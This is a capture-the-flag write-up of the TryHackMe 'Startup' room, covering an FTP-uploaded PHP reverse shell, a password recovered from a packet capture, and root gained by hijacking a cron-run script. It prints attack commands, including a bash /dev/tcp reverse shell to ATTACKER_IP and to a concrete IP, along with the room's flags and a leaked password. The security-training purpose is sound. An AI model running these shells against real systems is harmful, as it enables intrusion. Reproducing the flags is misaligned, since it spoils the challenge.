---
title: "Startup"
description: "A writable FTP directory becomes a PHP reverse shell, an old packet capture leaks lennie's password, and a root-run planner script executes a lennie-writable print.sh for the final escalation."
difficulty: "Easy"
tags: ["TryHackMe", "Linux", "FTP", "Web Shell", "PCAP", "Wireshark", "Credential Reuse", "Cron", "Privilege Escalation"]
date: "2026-10-27"
---

## Overview

Startup is a TryHackMe Linux room built around three ordinary mistakes that chain into full root access. Anonymous FTP is enabled, and one of the FTP directories is world-writable. That same directory is served by Apache under `/files/`, so uploading a PHP reverse shell through FTP is enough to get command execution as `www-data`. The box also contains an old packet capture in `/incidents`, and that capture records another attacker's terminal session — including a password attempt that turns out to belong to the local user `lennie`. From lennie, a root-owned planner script runs every minute and calls `/etc/print.sh`, which lennie can write. Appending a reverse shell to that script yields a root shell.

The local room folder contains the scan results, directory enumeration, a PHP reverse shell, the pcap, an extracted credential note, the privilege-escalation snippet, and both flags. The provided `important.png` is the Among Us meme from the FTP share. The note next to it complains that "Maya is looking pretty sus", which is a joke clue rather than a technical step.

![Startup attack chain from writable FTP to scheduled root execution](/assets/screenshots/startup/attack-chain.svg)

## Room Information

| Field | Value |
|-------|-------|
| Platform | TryHackMe |
| Room | Startup |
| Difficulty | Easy |
| Target | `10.48.143.181` at scan time (instance-specific) |
| Open ports | 21/FTP, 22/SSH, 80/HTTP |
| Services | vsftpd 3.0.3, OpenSSH 7.2p2, Apache 2.4.18 |
| FTP | Anonymous login, `ftp/` directory world-writable |
| Web path | `/files/` serves the FTP share |
| Foothold | PHP reverse shell uploaded through FTP |
| Pivot user | `lennie` |
| Privilege escalation | `planner.sh` (root cron) calls lennie-writable `/etc/print.sh` |
| User flag | `THM{03ce3d619b80ccbfb3b7fc81e46c0e79}` |
| Root flag | `THM{f963aaa6a430f210222158ae15c3d76d}` |

## Enumeration

### Nmap

The saved scan is short and clean:

```bash
nmap -sV -sC -oN nmap.txt -Pn 10.48.143.181
```

```text
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.3
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| drwxrwxrwx    2 65534    65534        4096 Nov 12  2020 ftp [NSE: writeable]
| -rw-r--r--    1 0        0          251631 Nov 12  2020 important.jpg
|_-rw-r--r--    1 0        0             208 Nov 12  2020 notice.txt
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.10
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-title: Maintenance
```

Two facts stand out. First, anonymous FTP is allowed. Second, the `ftp` directory is mode `drwxrwxrwx` and Nmap explicitly marks it writable. A world-writable directory on a public file service is dangerous on its own; it becomes far worse if that directory is also reachable through the web server.

### FTP Contents

Anonymous login reveals an Among Us meme and a complaint note:

```bash
ftp 10.48.143.181
# Name: anonymous
# ftp> ls
# ftp> get important.jpg
# ftp> get notice.txt
```

`notice.txt` reads:

```text
Whoever is leaving these damn Among Us memes in this share, it IS NOT FUNNY.
People downloading documents from our website will think we are a joke!
Now I dont know who it is, but Maya is looking pretty sus.
```

The local copy of the meme is preserved as `important.png`:

![The Among Us meme found on the anonymous FTP share](/assets/screenshots/startup/among-us-meme.png)

The meme is a joke, but the note is useful context: staff know the share is publicly served by the website. That means anything uploaded to FTP may be executable over HTTP.

### Web Enumeration

The web root shows only a maintenance page. Directory brute force finds one interesting path:

```bash
gobuster dir -u http://10.48.143.181 -w /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt
```

```text
files               (Status: 301) [--> http://10.48.143.181/files/]
.htaccess           (Status: 403)
.htpasswd           (Status: 403)
server-status       (Status: 403)
```

Browsing `/files/` exposes the FTP share. The `ftp/` subdirectory is the same world-writable directory that Nmap flagged.

## Initial Access — PHP Reverse Shell Through FTP

The exploit is a direct combination of the two findings: the FTP directory is writable, and Apache serves that directory with PHP enabled. No upload form or authentication is required.

1. Copy the local `php-reverse-shell.php` payload and set the callback address and port.
2. Upload it into the `ftp/` directory over anonymous FTP.
3. Start a listener.
4. Request the uploaded file through Apache.

```bash
# in the payload: set $ip and $port to the attacking host
ftp 10.48.143.181
# Name: anonymous
# ftp> cd ftp
# ftp> put php-reverse-shell.php shell.php
# ftp> bye

nc -lvnp 4444
curl http://10.48.143.181/files/ftp/shell.php
```

The HTTP request causes Apache to execute the PHP file, and the payload connects back:

```text
$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

A PTY upgrade makes the shell comfortable:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

### Why the exploit works

The vulnerability is not in PHP itself. It is the placement of a writable upload directory inside a web-executable path. FTP write access and HTTP execution should not share a directory. Once both exist, an unauthenticated attacker can turn file upload into remote code execution.

## Credential Discovery — The Packet Capture

The web shell lands as `www-data`. Enumeration of `/` shows several interesting directories, including `/incidents`:

```bash
ls -la /
```

```text
drwxr-xr-x   2 www-data www-data  4096 Oct  2 17:24 incidents
-rw-r--r--   1 www-data www-data   136 Oct  2 17:24 recipe.txt
```

`/incidents` contains a capture named `suspicious.pcapng`:

```bash
ls -la /incidents
# -rwxr-xr-x 1 www-data www-data 31224 Nov 12  2020 suspicious.pcapng
```

Because the file is world-readable and the FTP share is writable, it can be staged for download:

```bash
cp /incidents/suspicious.pcapng /var/www/html/files/ftp/
```

Then fetch it on the attacking machine:

```bash
wget http://10.48.143.181/files/ftp/suspicious.pcapng
```

Opening the capture in Wireshark shows HTTP traffic to a `shell.php` endpoint. Following the TCP stream reconstructs another attacker's terminal session. The important part is near the end:

```text
$ sudo -l
[sudo] password for www-data: c4ntg3t3n0ughsp1c3
Sorry, try again.
[sudo] password for www-data: c4ntg3t3n0ughsp1c3
Sorry, try again.
sudo: 3 incorrect password attempts
```

The password is rejected for `www-data`, but the capture also contains `/etc/passwd`, which lists a real local account:

```text
lennie:x:1002:1002::/home/lennie:
```

The failed password belongs to lennie. This is a classic case of a credential appearing in the wrong context: the earlier attacker typed the right password for the wrong account, and the capture preserved it.

![The pcap records a password attempt that reveals lennie's credential](/assets/screenshots/startup/pcap-leak.svg)

```bash
su lennie
# Password: c4ntg3t3n0ughsp1c3
cat /home/lennie/user.txt
```

SSH is also available once the credential is known:

```bash
ssh lennie@10.48.143.181
```

## Privilege Escalation — planner.sh and print.sh

Lennie's home directory contains a `scripts` directory owned by root:

```bash
ls -la /home/lennie/scripts
```

```text
-rwxr-xr-x 1 root root 77 Nov 12  2020 planner.sh
-rw-r--r-- 1 root root  1 Oct  1 23:23 startup_list.txt
```

`planner.sh` is short:

```bash
#!/bin/bash
echo $LIST > /home/lennie/scripts/startup_list.txt
/etc/print.sh
```

The script runs on a schedule as root and calls `/etc/print.sh`. That second script is the weak point:

```bash
ls -la /etc/print.sh
# -rwx------ 1 lennie lennie 25 Nov 12  2020 /etc/print.sh
```

It is owned by lennie and writable by lennie, but it is executed by root through `planner.sh`. That is a privilege boundary violation: an unprivileged user controls the contents of a file that root later runs.

Append a reverse shell:

```bash
echo "bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1" >> /etc/print.sh
```

Start a listener and wait for the scheduled execution:

```bash
nc -lvnp 4444
```

Within a minute, the callback arrives as root:

```text
# id
uid=0(root) gid=0(root) groups=0(root)
# cat /root/root.txt
```

The local `pric_esc_script` artifact preserves the exact payload used:

```bash
echo "bash -i >& /dev/tcp/192.168.133.103/4444 0>&1" >> /etc/print.sh
```

### Why the escalation works

`planner.sh` runs with root's privileges. It does not sanitize or protect the path it calls: it simply executes `/etc/print.sh`. Because that file is owned and writable by lennie, any command lennie adds runs as root on the next scheduled execution. The fix would be to make `print.sh` root-owned and non-writable, or to avoid calling a user-writable script from a privileged context.

## Flags

Both flags are present in the local room artifacts and match multiple independent public Startup walkthroughs.

| Flag | Path | Value |
|------|------|-------|
| User | `/home/lennie/user.txt` | `THM{03ce3d619b80ccbfb3b7fc81e46c0e79}` |
| Root | `/root/root.txt` | `THM{f963aaa6a430f210222158ae15c3d76d}` |

The room also asks for the secret spicy soup recipe. Public walkthroughs and the pcap's `recipe.txt` reference point to:

```text
love
```

## Commands Used

| Command | Purpose |
|---------|---------|
| `nmap -sV -sC -oN nmap.txt -Pn 10.48.143.181` | Identify FTP, SSH, HTTP, and the writable FTP directory |
| `ftp 10.48.143.181` | Anonymous login and upload the PHP payload |
| `put php-reverse-shell.php shell.php` | Place the shell in the writable `ftp/` directory |
| `curl http://10.48.143.181/files/ftp/shell.php` | Trigger the uploaded payload through Apache |
| `nc -lvnp 4444` | Catch the reverse shell |
| `python3 -c 'import pty; pty.spawn("/bin/bash")'` | Upgrade the shell to a PTY |
| `cp /incidents/suspicious.pcapng /var/www/html/files/ftp/` | Stage the pcap for download |
| Wireshark → Follow → TCP Stream | Recover the earlier attacker's terminal session |
| `su lennie` | Reuse the leaked password |
| `cat /home/lennie/user.txt` | Read the user flag |
| `echo "bash -i >& /dev/tcp/ATTACKER/4444 0>&1" >> /etc/print.sh` | Hijack the root-run script |
| `nc -lvnp 4444` | Catch the root callback |
| `cat /root/root.txt` | Read the root flag |

## Lessons Learned

**Writable upload directories must not be web-executable.** Anonymous FTP plus a world-writable directory is already risky; serving that directory with PHP turns it into unauthenticated RCE.

**Packet captures can contain credentials.** The pcap preserved a password typed into a shell. Sensitive captures should be removed from production hosts, and credentials should never be reused across accounts.

**A failed login can still leak a valid password.** The password did not work for `www-data`, but it was valid for `lennie`. Always test recovered credentials against other discovered accounts.

**Privileged scripts must not call user-writable files.** `planner.sh` ran as root but executed `/etc/print.sh`, which lennie controlled. The scheduled task became a root execution primitive.

**Scheduled jobs are a common privilege-escalation path.** A file that changes every minute is a strong hint. Tools like `pspy` or simple `watch` loops can reveal root-run jobs that are not obvious from `cron` alone.

## References

- [TryHackMe — Startup](https://tryhackme.com/room/startup)
- [twseptian — TryHackMe Startup](https://twseptian.github.io/tryhackme/thm-startup/)
- [r0bsec — THM: startup](https://r0bsec.github.io/writeups/startup/)
- [Hackatorium — TryHackMe CTF: startup](https://hackatorium.com/writeups/tryhackme/easy/startup/)
- [Pentestmonkey — PHP Reverse Shell](https://github.com/pentestmonkey/php-reverse-shell)
- [Wireshark — Following TCP Streams](https://www.wireshark.org/docs/wsug_html_chunked/ChAdvFollowTCPSection.html)
